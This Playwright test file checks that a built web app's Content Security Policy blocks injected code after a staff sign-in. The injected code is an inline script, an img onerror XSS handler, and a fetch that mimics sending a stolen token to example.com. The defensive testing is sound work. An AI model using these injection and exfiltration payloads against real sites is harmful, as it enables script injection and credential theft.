import { expect, test } from '@playwright/test';
import { signInStaff } from './helpers';

const APP = 'http://127.0.0.1:4173';

test('the built app works under its security policy, and the policy stops an injected script', async ({
  page,
}) => {
  const blocked: string[] = [];
  page.on('console', (m) => {
    if (/Content Security Policy/i.test(m.text())) blocked.push(m.text());
  });
  // Real sign-in: reaches Supabase, and /verify is a page only this build serves.
  await page.goto(`${APP}/sign-in?next=/production`);
  await signInStaff(page, 'staff3@storybook.test');
  await expect(page.getByRole('link', { name: 'Production' })).toBeVisible();
  expect(blocked).toEqual([]);

  const result = await page.evaluate(async () => {
    const w = window as unknown as { hacked?: string };
    const inline = document.createElement('script');
    inline.textContent = "window.hacked = 'inline'";
    document.body.append(inline);
    const box = document.createElement('div');
    box.innerHTML = '<img src="x:" onerror="window.hacked = \'handler\'">';
    document.body.append(box);
    const sent = await fetch('https://example.com/?stolen=token').then(
      () => 'sent',
      () => 'blocked',
    );
    await new Promise((r) => setTimeout(r, 300));
    return { hacked: w.hacked, sent };
  });
  expect(result).toEqual({ hacked: undefined, sent: 'blocked' });
  expect(blocked.length).toBeGreaterThanOrEqual(3);
});
